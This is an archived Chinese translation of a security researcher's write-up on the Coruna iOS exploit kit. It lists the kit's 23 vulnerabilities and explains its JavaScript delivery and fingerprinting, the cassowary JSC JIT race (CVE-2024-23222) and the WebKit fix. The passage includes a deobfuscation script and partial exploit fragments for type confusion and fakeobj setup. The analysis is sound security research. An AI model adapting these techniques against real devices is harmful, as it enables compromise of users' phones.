---
title: Coruna 漏洞利用框架深度技术分析（翻译）
author: nvme0n1p
blog_name: 溴化锂的笔记本
blog_url: https://nvme0n1p.dev/
source_url: https://nvme0n1p.dev/posts/coruna-exploit-analysis
published_at: '2026-05-12'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- 技术
summary: 过去几周，我深入研究了这个漏洞利用套件，它非常有趣，让我回想起了当年把 iOS 安全研究当作爱好的日子。在语音通话中琢磨各个阶段的工作原理，这个过程本身就充满乐趣；我觉得在遗忘之前，应该把这些内容记录下来。 如果你和我一样，喜欢在逐步分析中核实每一个细节，我完全理解；但我也明白，你可能只是想了解一个高层概览。因此，我决...
license: 版权归原作者所有
content_hash: sha256:b78c1e97fda161a26de7d1e81527ffdd489cef23a650cb80746d023ae23abbbb
---

> **原文标题**：Coruna 漏洞利用框架深度技术分析（翻译）
> **作者 / 博客**：nvme0n1p（[溴化锂的笔记本](https://nvme0n1p.dev/)）
> **原文链接**：<https://nvme0n1p.dev/posts/coruna-exploit-analysis>
> **发布日期**：2026-05-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> ⚠️

> 原文链接：[Deep dive and technical analysis of the Coruna exploit framework](https://littlelailo.github.io/writeups/coruna.html)

> 翻译润色来自：kimi k2.6 / glm 5.1

## 1. 前言

过去几周，我深入研究了这个漏洞利用套件，它非常有趣，让我回想起了当年把 iOS 安全研究当作爱好的日子。在语音通话中琢磨各个阶段的工作原理，这个过程本身就充满乐趣；我觉得在遗忘之前，应该把这些内容记录下来。

如果你和我一样，喜欢在逐步分析中核实每一个细节，我完全理解；但我也明白，你可能只是想了解一个高层概览。因此，我决定将每个子章节都作为独立部分来撰写，这意味着你可以轻松跳过任何一级或二级标题，而不会遗漏太多上下文。除此之外，我还决定将所有四级标题设为可折叠，只在那里讨论非常深入的技术细节，这样就可以轻松跳过它们。

同样，我不确定你的知识水平如何。因此，我在文章的参考部分引用了相关主题的其他文章。

现在请享受阅读吧 :)

## 2. 发现

Google 威胁情报小组（GTIG）和 iVerify 都发布了关于一个名为 Coruna 的漏洞利用套件的博客文章，该套件覆盖 iOS 13.0 至 17.2.1。他们没有提供样本，但由于 GTIG 公布了攻击使用的 URL 列表，其中一些 URL 仍然活跃，我得以获取到针对 iOS 17.1 的流量捕获，并以此为基础进行分析。

### 2.1. GTIG 与 iVerify

3月3日，[GTIG](https://cloud.google.com/blog/topics/threat-intelligence/coruna-powerful-ios-exploit-kit) 和 [iVerify](https://iverify.io/blog/coruna-inside-the-nation-state-grade-ios-exploit-kit-we-ve-been-tracking) 都发布了关于他们长期追踪的一款国家级 iOS 漏洞利用套件的博客文章。该套件最初被一家监控公司的客户使用，后来又被用于对乌克兰网站和中国赌博网站发起水坑攻击。在其中一个网站上，攻击者托管了该套件的调试版本，使 GTIG 得以获取漏洞名称（可能还有很多调试打印信息——真想看看这些）。因此，他们发布了一个包含全部 23 个漏洞的详细表格，涵盖名称、用途、CVE 等信息：

| 漏洞类型 | 内部名称 | 目标版本 | 修复版本 | CVE |
| --- | --- | --- | --- | --- |
| WebContent 读写 | buffout | 13 到 15.1.1 | 15.2 | CVE-2021-30952 |
| WebContent 读写 | jacurutu | 15.2 到 15.5 | 15.6 | CVE-2022-48503 |
| WebContent 读写 | bluebird | 15.6 到 16.1.2 | 16.2 | 无 CVE |
| WebContent 读写 | terrorbird | 16.2 到 16.5.1 | 16.6 | CVE-2023-43000 |
| WebContent 读写 | cassowary | 16.6 到 17.2.1 | 16.7.5, 17.3 | CVE-2024-23222 |
| WebContent PAC 绕过 | breezy | 13 到 14.x | ? | 无 CVE |
| WebContent PAC 绕过 | breezy15 | 15 到 16.2 | ? | 无 CVE |
| WebContent PAC 绕过 | seedbell | 16.3 到 16.5.1 | ? | 无 CVE |
| WebContent PAC 绕过 | seedbell_16_6 | 16.6 到 16.7.12 | ? | 无 CVE |
| WebContent PAC 绕过 | seedbell_17 | 17 到 17.2.1 | ? | 无 CVE |
| WebContent 沙箱逃逸 | IronLoader | 16.0 到 16.3.1（<= A12 为 16.4.0） | 15.7.8, 16.5 | CVE-2023-32409 |
| WebContent 沙箱逃逸 | NeuronLoader | 16.4.0 到 16.6.1（A13 - A16） | 17.0 | 无 CVE |
| PE（权限提升） | Neutron | 13.X | 14.2 | CVE-2020-27932 |
| PE（信息泄露） | Dynamo | 13.X | 14.2 | CVE-2020-27950 |
| PE | Pendulum | 14 到 14.4.x | 14.7 | 无 CVE |
| PE | Photon | 14.5 到 15.7.6 | 15.7.7, 16.5.1 | CVE-2023-32434 |
| PE | Parallax | 16.4 到 16.7 | 17.0 | CVE-2023-41974 |
| PE | Gruber | 15.2 到 17.2.1 | 16.7.6, 17.3 | 无 CVE |
| PPL 绕过 | Quark | 13.X | 14.5 | 无 CVE |
| PPL 绕过 | Gallium | 14.x | 15.7.8, 16.6 | CVE-2023-38606 |
| PPL 绕过 | Carbone | 15.0 到 16.7.6 | 17.0 | 无 CVE |
| PPL 绕过 | Sparrow | 17.0 到 17.3 | 16.7.6, 17.4 | CVE-2024-23225 |
| PPL 绕过 | Rocket | 17.1 到 17.4 | 16.7.8, 17.5 | CVE-2024-23296 |

这是 GTIG 发布的表格，有两个小细节我不太确定：根据选择代码来看，buffout 可能从 iOS 11 起就可以被利用；Rocket 被列在 [17.4 安全公告](https://support.apple.com/en-us/120893) 中。但该漏洞在 iOS 版本早于 iOS 13 时会提前退出，因此我并无证据表明 buffout 可在更低版本上被利用。正如我们将在 seedbell 的[分析](https://littlelailo.github.io/writeups/coruna.html#seedbell_ana)中看到的，我现在知道所有 seedbell 变体都已在 iOS 18.0 beta 1 中被修补。

除了这个表格，关于漏洞本身公开的信息非常少。不过 GTIG 提到他们将在稍后发布根因分析（RCA），一旦发布我一定会在这里附上链接。iVerify 和 GTIG 都已经对植入物进行了深入分析，因此我不会在这篇文章中重点关注它。

### 2.2. 获取样本

当这些文章发布时，我非常兴奋，主要是因为近期没有任何关于 iOS 漏洞利用的大型公开分析，还因为表格中有一些条目没有 CVE、甚至没有修复版本，这表明这些漏洞尚未进行过根因分析。我特别对 seedbell PAC 绕过感兴趣，因为我过去对用户态 PAC 做过大量研究。

但由于 GTIG 和 iVerify 都没有发布任何样本，最初我自己分析它们似乎是不可能的。后来我得知 GTIG 文章中列出的一些 URL 仍然活跃，甚至还有人自愿感染自己的设备，希望能获得越狱工具。这是一个非常糟糕的主意，我至今仍不理解 GTIG 为何要公布仍在提供服务的 URL，但这使我得以获取样本并进行这次分析。这也可能让早期 iOS 17 版本的越狱成为可能。所以总的来说，我欢迎 GTIG 分享样本，但理想情况下这应该以一种受控的方式进行——例如，他们可以省略 JIT 加载器或初始 RCE 阶段，以防止他人轻易武器化该套件，但仍允许分析漏洞并将其用于越狱，而后者可以用来更好地分析未来的漏洞链。

感谢 [Alfie](https://x.com/alfiecg_dev)，我得以获取到针对运行 iOS 17.1 的手机的原始流量捕获。在初始分析期间，我以为最终会遇到障碍，因为漏洞利用套件会进行 Diffie-Hellman 密钥交换然后加密后续阶段，但正如我们将看到的，令我惊讶的是情况并非如此。

该捕获包含以下文件：

```
377bed7460f7538f96bbad7bdc2b8294bdc54599.js
4817ea8063eb4480e915f1a4479c62ec774f52ce.min.js
4a75f0551eba446b4fa35127024a84b71d9688d6.js
6beef463953ff422511395b79735ec990bed65f4.js
7a7d99099b035b2c6512b6ebeeea6df1ede70fbb.js
9af53c1bb40f0328841df6149f1ef94f5336ae11.js
bef10a7c014b826e9dd645984e80baf313c1635f.js
favicon.ico
group.html
```

它来自其中一个中国赌博网站，所以我拿到的是他们版本的套件和植入物。该套件的其他变体可能有所不同，但根据背景来看，我怀疑任何一个部署都没有做大的改动。

### 2.3. 相关行动

事态出现了非常有趣的转折：大约三周后的18日，[GTIG](https://cloud.google.com/blog/topics/threat-intelligence/darksword-ios-exploit-chain)、[iVerify](https://iverify.io/blog/darksword-ios-exploit-kit-explained) 和 [Lookout](https://www.lookout.com/threat-intelligence/article/darksword) 都发布了关于另一款名为”DarkSword”的 iOS 漏洞利用套件的博客文章。这是 Lookout 通过跟踪 Coruna 的 C2 基础设施，并在同一 IP 地址上发现了一个提供类似漏洞利用套件的域名而发现的。由于该套件后来也在 GitHub 上被泄露，我推测其他人也做了同样的事情。所以 GTIG 不仅暴露了 Coruna 正在活跃服务的 URL，而且还促成了另一个套件的发现。由于 DarkSword 完全用 JavaScript 编写且完全没有混淆，它更容易分析，并且已经有一些关于它的文章（例如关于[内核漏洞](https://gist.github.com/Muirey03/8c8370258e32bafaf99e72ec90258c8d)的分析）。如果我有时间，我可能仍然会决定再写一篇关于它的分析并在这里附上链接。

尽管 DarkSword 与 Coruna 由同一运营方使用，但这两个套件差异显著，且 Coruna 存在大量可被开发者复用的工程痕迹，因此我认为它们并非出自同一开发实体。相反，看起来运营商是从两个不同来源获取了这些套件。

## 3. 技术分析

本节我将对套件展开全面分析，从着陆页讲起，直至 SPTM/PPL 绕过。由于只有 iOS 17.1 版本的流量捕获，此分析仅限于该版本套件中使用的漏洞，即 cassowary（WebContent 读写）、seedbell_17（PAC 绕过）、Gruber（内核读写）和 Rocket（PPL/SPTM 绕过）。我尚未分析 Sparrow（PPL 绕过——暂时 ;）。我不会深入分析植入物本身，因为 GTIG 和 iVerify 都已经对其进行了深入分析。除了漏洞本身，我还将涵盖围绕它们的大量基础设施以及中间阶段，如 MachO 加载框架。

Cassowary 源于 JIT 编译器线程与主线程之间的竞态条件，并被转化为类型混淆。随后将其升级为经典的 fakeobj 和 addrof 原语，并通过 3 个阶段升级到 WebContent 进程中的完整读写能力。随后框架检测 PAC；若存在，则通过 seedbell_17 获取 PACIZA 签名原语，然后将其升级为 8 参数函数调用原语。有了调用任意函数的能力和 WebContent 进程中的完整读写能力，该套件随后使用一个模块将 MachO 文件加载到内存中并执行它。这个 MachO 文件通过共享内存缓冲区与 JavaScript 通信，并下载一个配置文件以及另外两个阶段，后者包含内核 LPE Gruber 和 PPL/SPTM 绕过 Rocket。Gruber 是 vm 子系统中的竞态条件，会导致 vm_object 上的引用计数减少，随后将其转化为 pUAF，并进一步升级为物理映射原语，从而获得内核读写能力。之后使用 GFX 协处理器通过 Rocket 绕过 PPL/SPTM，创建一个自引用页表项，从而允许套件写入任何物理地址。之后的植入物加载阶段，我没有进一步分析。

### 3.1. 投递（+ JS 框架）

本节涵盖漏洞利用套件的投递机制以及编排漏洞利用的主要 JavaScript 框架，通过加载不同模块来完成各个漏洞利用阶段。模块本身将在下一节中进一步探讨。

#### 3.1.1. group.html

漏洞利用套件通过 group.html 投递，可以分为以下组件：

- 禁用页面缓存的 HTML meta 标签
- 一个包含两个不同部分的 script 标签，用于投递漏洞利用
- Google 和 Cloudflare 跟踪链接

#### 3.1.2. 嵌入式 JavaScript

嵌入式 JavaScript 分为两个部分：第一部分负责实际的漏洞利用，第二部分负责指纹采集。代码经过压缩和轻度混淆，具体使用了三种技术：

- 变量名被替换为无意义的字符串；这种映射似乎是确定性完成的，因为跨源文件是稳定的
- 整数通常通过将其转换为简单表达式（主要是异或）来混淆，例如 `(1163411831 ^ 1146639985)`
- 许多字符串被转换为 `[115,118,...,39,32,114].map(p=>String.fromCharCode(p^66)).join("")` 的形式，使用随机的异或密钥

我无法将这种混淆模式与任何已知的公共混淆器关联起来（最接近的是 [Metasploit 的](https://github.com/rapid7/metasploit-framework/wiki/How-to-obfuscate-JavaScript-in-Metasploit/5a82dc86ec8cef1d48be35a25d01fd64839e3ef1)，但看起来是定制的）。

#### 3.1.2.1. 编写”反混淆器”

（点击展开）
变量重命名无从着手，但对于整数和字符串，我决定编写几个正则表达式，然后就地计算表达式：

```
const stringRegex = /\[\d+(, ?\n?\d+)*\]\.map\((.) ?=> ?({return )?String\.fromCharCode\(\2 ?\^ ?(\d)+\)(;?})?\)\.join\(\"\"\)/g;
    const xorRegex = /\(-?(\d){3,} \^ -?(\d){3,}\)/g;
    const addRegex = /\(-?(\d){3,} \+ -?(\d){3,}\)/g;

    const matches = [...fileText.matchAll(stringRegex)];
      for (const match of matches) {
        const expr = match[0];
        let replacement = '';
        try {
          replacement = eval(expr);
        } catch (e) {
          replacement = expr;
        }
        replacement = "\"" + replacement + "\"";
        output = output.replace(expr, replacement);
      }
      ...
```

之后，我将反混淆后的压缩 JavaScript 通过 js-beautify 运行，然后开始在支持变量重命名的 IDE 中逆向它，尽可能在注释中跟踪原始变量名，这样我仍然可以在 JS 文件之间交叉引用它们。

第二部分仅负责指纹采集，快速总结如下：1 秒后它会——

- 检查浏览器是否存在漏洞，如果是：
- 获取客户端的 IP 地址
- 从用户代理获取操作系统版本
- 将这些信息发送到服务器

第一部分将初始化一个我命名为 dispatcher 的大对象，负责管理多个不同的 JavaScript 模块。它已经内置了两个模块，编码为 base64 字符串，但也支持稍后通过传递 base64 或 XMLHttpRequest 加载新模块。

模块可以通过其哈希值访问，两个已加载的模块是：

- `57620206d62079baad0e57e6d9ec93120c0f5247`：一个杂项辅助库
- `14669ca3b1519ba2a8f40be287f646d4d7593eb0`：主漏洞利用模块

从长度来看，这些哈希应为 SHA1，但我未能找到任何字符串，其哈希值与它们匹配。由于 GTIG 提到他们有这个套件的调试版本，我想知道哈希是否是在该版本上生成的，或者我们是否能够通过它获取真实名称。

#### 3.1.2.2. 辅助模块

辅助模块包含处理数字的类，因为 JavaScript 无法原生表示 64 位整数。有一个类将 64 位数字保存在两个 32 位部分中，然后处理 JSValue、浮点数或 BigInt 的输入和输出，并对其进行基本数学运算。第二个类用于在不同类型之间进行转换，使用众所周知的技巧：让 ArrayBuffer 在不同类型的 JS 数组和 DataView 之间共享。除此之外，还有处理不同字符串的函数，基本上是在 UTF-16 和 UTF-8 之间转换、处理字节数组以及基于类似 LZW 压缩的字符串解压缩。还有一些粘合代码，主要是将不同数字表示形式粘合在一起。这是我注意到这个套件普遍存在的一个问题：通常有多个相同逻辑的实现，可能是因为不同的开发团队在不同的链部分工作，后来他们不得不将所有这些集成在一起，但没有做适当的工程工作来统一代码库。

在大型 dispatcher 对象之外，主脚本将设置 dispatcher 获取模块的基础 URL 和一个 cookie。根据博客文章，这个 cookie 对每个受害者是唯一的。cookie 被前置到模块的哈希值，然后通过 JS SHA1 实现计算整个内容的 SHA1 哈希，加上”.js”后缀后从基础 URL 获取模块。

10毫秒后（推测是为了让页面的其余部分加载完成），主函数被调用，返回值被发送回服务器。主函数将初始化主漏洞利用模块，该模块允许以下配置：

- 发送日志数据的 URL（此部署中未设置）
- 用于稍后获取配置和动态库（MachO 链接器、LPE 和植入物）的资源 URL
- 用于解密所有获取的动态库/配置的 ChaCha20 密钥（此密钥在脚本中硬编码）
- 允许在无头浏览器/自动化环境下继续运行的布尔值（部署中为 false）
- 启用日志记录的布尔值（部署中为 false）
- navigator.platform
- navigator.userAgent

随后，若未在 Safari 或 AppleWebKit 中运行，它将报错退出，并从用户代理解析 iOS 版本。看起来除了常规 Safari 之外，该漏洞利用套件还支持从 iTunes Store 运行，这通过在 JS 中匹配用户代理中的 MobileStore 字符串，以及稍后在 LPE 阶段中体现。对于所有这些值，代码更新一个我称为 device_properties 的全局结构。最后一步是根据版本特定的值更新此结构。有趣的是，这样做的方式是遍历按最旧版本排序的版本数组，然后让更新的版本覆盖更旧的属性。我觉得这很巧妙，因为它允许在属性改变时轻松更新，而不必每次都完全复制它们。

之后，如果运行在 macOS 上（通过 platform 或 TouchEvent 不存在来检测），或者 iOS 版本低于 iOS 13，漏洞利用主函数将报错退出。对于 iOS 16 及更高版本，它们使用主模块中的辅助函数检测[锁定模式](https://support.apple.com/en-us/105120)（LDM），该函数将检查 RTC JS 接口（例如 RTCPeerConnection）是否存在、WebGLRenderingContext 是否存在，以及通过 `<math>` HTML 标签的数学文本渲染是否正常工作，如果检测到则退出。类似地，如果设备在无头浏览器中（通过 navigator.webdriver 检测）或在隐私浏览模式中（通过 indexedDB 或 localStorage 检测），它也会退出，除非配置允许继续。我认为这强烈暗示该套件已经在某种自动化设置中测试过，这种检测被设为非致命的。

指纹采集完成后，它将根据 iOS 版本选择对应的 WebContent 读写漏洞利用模块。如果找不到，它将再次退出（例如运行 iOS 17.3 或更高版本的设备就是这种情况），然后调用它最多 20 次以获取读写能力。在此捕获中，选择了 `e3b6ba10484875fabaed84076774a54b87752b8a`，即 cassowary 漏洞利用。

获得读写能力后，它可通过比较 WebAssembly.Table 与 WebAssembly.Instance 对象函数指针的高 32 位来检测 PAC；如果相同则假定没有 PAC。由此他们还获得了指向 JavaScriptCore (JSC) 的函数指针，从中可以回溯到 MachO 头部（在页面开头搜索 `0xFEEDFACF`），然后从中读取 CPU 类型以确定运行在 ARM 还是 Intel 上。这用于对配置值进行最后一轮更新以选择正确的漏洞利用，然后 device_properties 对象被冻结。

若检测到 PAC，则需要予以绕过。为此，它们调用一个辅助函数，该函数将根据 iOS 版本加载一个 PAC 绕过模块并调用它，以导出一个签名器对象，允许外部调用从那时起使用任何密钥和上下文进行签名。对于其中两个 PAC 绕过，除了 PAC 绕过模块（`29b874a9a6cc9fa9d487b31144e130827bf941bb`（seedbell_17）或 `9db8a84aa7caa5665f522873f49293e8eebccd5c`（可能是 seedbell_16.6））之外，还加载了一个辅助模块（`477db22c8e27d5a7bd72ca8e4bc502bdca6d0aba`），该模块导出 dyld 共享缓存解析功能到主 PAC 绕过模块。对于此捕获，加载了 seedbell_17，因为它针对的是具有 PAC 的设备上的 iOS 17.1。

在获得读写及任意函数调用能力后，该套件随即加载原生代码并执行其 LPE。为此它将加载最后一个 JavaScript 模块（在此捕获中为 `c03c6f666a04dd77cfe56cda4da77a131cbb8f1c`），然后该模块执行 JITBox 绕过，并使用一段 shellcode 来链接一个 MachO（以内联 base64 压缩存储），然后使用 JavaScript 获取配置和另外两个动态库并加载执行，后者是权限提升阶段。

总体而言，其设计相当巧妙：它在另一个线程上执行原生代码的同时维持 JS 代码执行，并通过数组在两者之间通信。我将在 [MachO 加载器框架](https://littlelailo.github.io/writeups/coruna.html#h_macho_loader_framework) 部分进一步详述这一点。

这就是整个链，让我们详细看看各个模块：

### 3.2. WebKit 读写

注意：这是我首次深入研究 JSC JIT 漏洞，因此某些细节可能不够准确。我很乐意接受任何修正，如果有人发布其他分析文章，我也会链接到这里。

该漏洞是 JSC 属性观察点机制中的一个弱点，可以通过竞态编译器线程和主线程将其转化为类型混淆。这然后被升级为经典的 fakeobj 和 addrof 原语，从那里通过数组 butterfly 从相对写入升级到绝对写入，然后通过 WebAssembly (Wasm) 全局变量升级到完整读写。

别担心——上面段落中一半的术语我在开始时也不理解，这就是为什么我专门写了下一节，在讨论漏洞之前更详细地解释一些概念。

#### 3.2.1. 理解漏洞所需的信息

为了彻底理解其原理，我们需要涉及大量背景知识。我将尝试在这里总结我的整个心智模型，既帮助经验较少的人更好地理解，也可能会让更有经验的人发现其中的缺陷。话虽如此，整个过程太复杂了，无法在一个章节中完全涵盖，所以我强烈建议阅读[这篇](https://webkit.org/blog/10308/speculation-in-javascriptcore/)关于 JSC 中 JIT 的非常长但非常好的博客文章，以及可能还有[这个](https://zon8.re/posts/jsc-internals-part1-tracing-js-source-to-bytecode/)[博客](https://zon8.re/posts/jsc-internals-part2-the-llint-and-baseline-jit/)[文章](https://zon8.re/posts/jsc-part3-the-dfg-jit-graph-building/)[系列](https://zon8.re/posts/jsc-part4-the-dfg-jit-graph-optimisation/)，这些帮助我更好地理解了一些不同的 JIT 阶段。

JavaScript 是一种弱类型语言，这意味着同一个变量在运行时可以持有不同类型的值。例如，一个变量最初可以持有一个整数，后来持有一个字符串。因此，即使是简单的加法操作也可能有非常复杂的实现，因为它们需要考虑不同的变量类型（例如，“相加”两个字符串会将它们连接起来）。这使得 JS 执行相当慢，但现代 Web 应用程序有性能需求，需要以某种方式变得更快。为了加速执行，所有现代浏览器都有一个即时（JIT）编译器，它将 JS 字节码（解释器使用的 JS 代码的中间表示）编译为原生机器码。然后，在编译完成后，浏览器将跳转到编译后的代码并执行它而不是解释字节码，这要快得多。但即使这样还不够，因为基本上这只意味着 Web 开发者会写更多会导致网站再次卡顿的代码，所以在这个已经非常复杂的编译过程之上，JIT 做了大量的优化工作来使代码运行更快，这反过来又创造了更多的复杂性，从而为漏洞创造了更多攻击面。

由于编译本身属于计算密集型操作，JIT 仅会编译”热”代码，即被执行多次的代码。在 JSC 中，函数通过不同的 JIT 进行”分层升级”，这些 JIT 做越来越激进的优化，以在编译时间和因更快执行而节省的时间之间取得良好的平衡。

除了减少浪费工作的机会外，这还允许运行时在所谓的分析阶段收集（类型）信息，然后可以在实际编译阶段用于更好的优化，从而带来又一个性能提升。

类型系统中还有一个重要的部分需要理解才能理解这个漏洞：JS 对象又是一种非常通用的类型，可以以多种不同方式使用，因此应该对它们应用不同的优化。因此，在 JSC 中所有对象都持有一个指向所谓结构的指针，该结构包含对象的描述，具体来说就是对象持有哪些属性以及它们在对象中存储在哪里。

举个具体例子：假设有一个对象 obj，拥有 prop1 和 prop2 两个属性，该对象将持有一个指向结构的指针，该结构声明：prop1 存储在内联偏移 0x10 处，prop2 存储在内联偏移 0x18 处。当 JS 程序访问 obj.prop1 时，运行时将读取结构指针，在其中找到 prop1 及其在对象中的偏移，然后从该偏移读取值。多个对象可以有相同的结构，但类型系统只能向前移动——意思是如果你给对象添加一个新属性，它将转换到一个新结构，但如果你删除同一个属性，它不会转换回旧结构，而是转换到另一个新结构。

JIT 编译包含多个阶段，与我们相关的是控制流分析（CFA）和常量折叠。在 CFA 期间，JIT 将类型预测转换为类型证明，例如允许加法操作只发出整数加法指令，如果它能证明两个操作数始终是整数（且不会溢出）。常量折叠是一种优化，允许 JIT 在编译期间预计算值，例如如果我们有 `let a = 1 + 2;`，JIT 可以预计算 a 的值为 3，然后直接发出该值而不是加法指令。

这在 JSC 中不仅仅限于简单的算术运算。例如如果我们有 `let a = obj.prop1;` 并且 JIT 能证明 obj 始终具有相同的结构且 prop1 始终存储在偏移 0x10，它可以从 `obj + 0x10` 加载而不是做完整的属性访问逻辑，这要快得多。

JSC 甚至更进一步，试图预测 obj.prop1 是否始终是相同的值。例如如果 prop1 始终是 1.1，它可以预计算 a 的值为 1.1 并发出该值而不是加载指令。虽然对于不太复杂的情况，人们可以很容易地看到运行时检查如何足以进行验证（`if (struct(obj1) != S1) {fallback();}`），但对于更复杂的情况，这很难通过运行时检查来解决。因此，JIT 有另一个称为观察点的功能，它可以在对象上设置。若在运行时此类观察点被触发，运行时将作废已编译代码并回退至解释器。这些与运行时检查很好地互补，因为虽然运行时检查必须在热函数内部并因此在每次调用函数时运行，但观察点可以设置在非常不可能发生的操作上，然后不需要发出运行时检查，因为如果它们曾经触发，代码将被保证无效。所以观察点允许更激进的优化，比如上面的那个。

有两种与我们相关的观察点类型：属性替换观察点和结构转换观察点。

属性观察点在对象的属性被更改时触发。例如如果我们有 `obj.prop1 = 1.1;` 然后后来 `obj.prop1 = 2.2;`，并且在两者之间 JIT 决定对 prop1 设置观察点，第二次赋值将触发观察点从而使编译后的代码无效。

结构转换观察点在对象的结构发生变化时触发。例如如果我们有 `obj.prop1 = 1.1;` 然后后来 `delete obj.prop1;`，obj 将转换到一个新结构，如果 JIT 在旧结构上设置了观察点，它将触发并使编译后的代码无效。重要的是，转换观察点只能设置在”叶子”结构上，即结构树中没有子节点的结构，意味着它们不是任何转换的源。这样做的主要理由是，如果一个结构在树中有子节点，那么这个观察点很有可能会触发从而使代码无效，这太昂贵了，所以 JIT 宁愿不做这个优化。

#### 3.2.2. 漏洞

Cassowary 作为 CVE-2024-23222 被修复，[Apple 安全公告](https://support.apple.com/en-us/120304)声明：

```
WebKit
适用于：iPhone XS 及更新机型、iPad Pro 12.9 英寸第 2 代及更新机型、iPad Pro 10.5 英寸、iPad Pro 11 英寸第 1 代及更新机型、iPad Air 第 3 代及更新机型、iPad 第 6 代及更新机型以及 iPad mini 第 5 代及更新机型
影响：处理恶意制作的 Web 内容可能导致任意代码执行。Apple 知道有报告称此问题可能已被利用。
描述：类型混淆问题已通过改进检查得到解决。
WebKit Bugzilla：267134
CVE-2024-23222
```

从中我们获得了 Bugzilla ID 267134，[报告](https://bugs.webkit.org/show_bug.cgi?id=267134)仍然保密，但我们可以在 WebKit 仓库中找到修复该问题的提交：

- [64714692967ad278155fcae66c5cb0f853b3bf34](https://github.com/WebKit/WebKit/commit/64714692967ad278155fcae66c5cb0f853b3bf34)：修复漏洞
- [66f60deae730514621d3f9c5e620aaa76e03f8f8](https://github.com/WebKit/WebKit/commit/66f60deae730514621d3f9c5e620aaa76e03f8f8)：后续提交（据我理解，意识到一些代码不再需要并可以移除）

#### 3.2.2.1. 提交信息

```
commit 64714692967ad278155fcae66c5cb0f853b3bf34
Author: Yusuke Suzuki <已编辑>
Date:   Thu Jan 25 01:25:49 2024 -0800

    [JSC] DFG 常量属性加载应在主线程检查有效性
    https://bugs.webkit.org/show_bug.cgi?id=267134
    rdar://120443399

    由 Mark Lam 审查。

    考虑以下情况，

        CheckStructure O, S1 | S3
        GetByOffset O, offset

    并且 S1 -> S2 -> S3 结构转换发生。
    通过与编译器并发更改对象，可能在 CFA 期间用 O + S2 常量折叠属性。
    虽然我们在 S1 和 S3 中插入了观察点，但我们无法注意到 S2 中属性的变化。
    如果我们在运行代码之前将 O 更改为 S3，CheckStructure 通过并且我们可以使用从 O + S2 加载的值。

    1. 如果 S1 和 S3 的转换都已经被 DFG / FTL 观察到，那么我们不需要关心这个问题。
       CheckStructure 确保 O 是 S1 或 S3。并且两者都有在转换发生时触发的观察点。
       所以，如果我们在编译期间从 S1 转换到 S2，它已经使代码无效。
    2. 如果只有一个结构（S1），那么我们可以通过在主线程检查此条件来保持当前优化。
       CheckStructure 确保 O 是 S1。这意味着如果在主线程满足此假设，我们可以安全地继续使用此代码。
       为了检查此条件，我们添加了 DesiredObjectProperties，它记录 JSObject*、偏移、值和结构。
       在编译结束时，在主线程中，我们检查此假设是否仍然满足。

commit 66f60deae730514621d3f9c5e620aaa76e03f8f8
Author: Yusuke Suzuki <已编辑>
Date:   Thu Jan 25 01:25:49 2024 -0800

    [JSC] 移除 DFGDesiredObjectProperties
    https://bugs.webkit.org/show_bug.cgi?id=267134
    rdar://120443399

    由 Mark Lam 审查。

    当我们将结构限制为只有一个时，在保持对象结构不变的情况下，无法在不触发属性替换观察点的情况下更改属性。因此移除 DFGDesiredObjectProperties。
```

更改在一个名为 `tryGetConstantProperty` 的函数中，该函数负责在给定基址和偏移的情况下获取值，同时验证基址在一组结构中并保证返回后值不会改变。

为此，旧函数首先在集合中的所有结构上放置属性替换观察点，然后获取基址上的 cell 锁并验证基址的结构在集合中。如果所有这些都成立，它将使用 `getDirectConcurrently` 从 `base + offset` 读取值并返回。其理由是值不可能在不触发某个属性替换观察点并使代码无效的情况下改变，或者如果基址的结构被更改，运行时检查将不会通过，代码将回退到解释器处理此对象。开发者没有注意到的是，基址可以被转换到不在集合中的结构，其属性被修改，然后转换回集合中的不同结构，这允许在不触发任何观察点的情况下修改值，同时仍然通过运行时检查。

修复方案是将此优化进一步限制为：

- 集合只有一个结构——因为结构转换只是”向前”的，我们永远不能离开此结构，进行修改然后再回到它，所以这是安全的
- 集合中的所有结构都被转换观察——因为那样我们同样不能在不触发观察点从而使代码无效的情况下从结构转换离开

#### 3.2.3. 漏洞利用

在本节中，我们将基于反混淆和清理后的代码来探讨漏洞利用。

在开始之前，我想提一下，通常这些漏洞利用是以闭环方式开发的，开发者与 JIT “共舞”直到它给出期望的代码生成。因此，一些代码可能是该过程的遗留物，可能并非漏洞利用工作所严格需要的。

这很重要，因为这意味着可能不是每一行代码都有好的理由，但我仍然会尝试提供一个解释。

漏洞利用的高层思路是通过让 `tryGetConstantProperty` 在 CFA 期间成功并返回一个浮点数组来毒害 JIT 编译器的类型信息，但在运行时实际上在一个对象数组上运行函数。这样他们就可以对指针执行优化的浮点操作，轻松创建 fakeobj 原语。具体来说，cassowary 将给指针加 0x10，将其从对象开头（JSCell 头部和 butterfly 指针所在的位置）移动到第一个完全由攻击者控制的内联属性，访问未对齐指针时该属性将被解释为 JSCell 头部。

这基本上导致了以下代码模式，他们围绕它构建漏洞利用：

```
let i32Arr = new Uint32Array(2);
let f64Arr = new Float64Array(i32Arr.buffer); // 与 i32Arr 共享同一缓冲区
function jitted_func() {
    // 做魔术
    // [...]
    let typeConfused = obj.p1 // 由于 CFA，JIT 认为 obj.p1/typeConfused 始终是 64 位浮点数组，实际上我们传递的是一个包含对象指针的数组
    f64Arr[0] = typeConfused[1]; // 因此，这变成了一个简单的存储，我们将指针作为浮点数存储到数组中
    i32Arr[0] = i32Arr[0] + 16; // 然后我们将指针增加 0x10（i32Arr 和 f64Arr 共享同一缓冲区/操作同一内存）
    typeConfused[1] = f64Arr[0]; // 然后我们将其存回，由于类型混淆，这又是一个简单的存储，但现在在原始数组中我们有一个指向对象第一个属性而不是 JSCell 头部的指针
```

现在为了触发这个漏洞，obj 需要被观察为结构类型 S1 或 S3，并且 `tryGetConstantProperty` 在 CFA 期间成功。为此，漏洞利用首先创建一个包含 3 个结构的结构树/链：S1 -> S2 -> S3（实际上这个链还有一些我省略的临时结构）。

```
function newTarget() {} // 单个构造函数，使 structS1 和 structS3 共享相同的结构类型
let structS1 = Reflect.construct(Object, [], newTarget);
let structS3 = Reflect.construct(Object, [], newTarget);
// 此时 structS1 和 structS3 具有相同的结构
structS1.p1 = floatArrWProp1;
structS1.p2 = floatArrWProp1;
structS3.p1 = 0x1337;
structS3.p2 = 0x1337;
// 现在 structS1 和 structS3 又具有相同的结构，这就是我们的"S1"
delete structS3.p2;
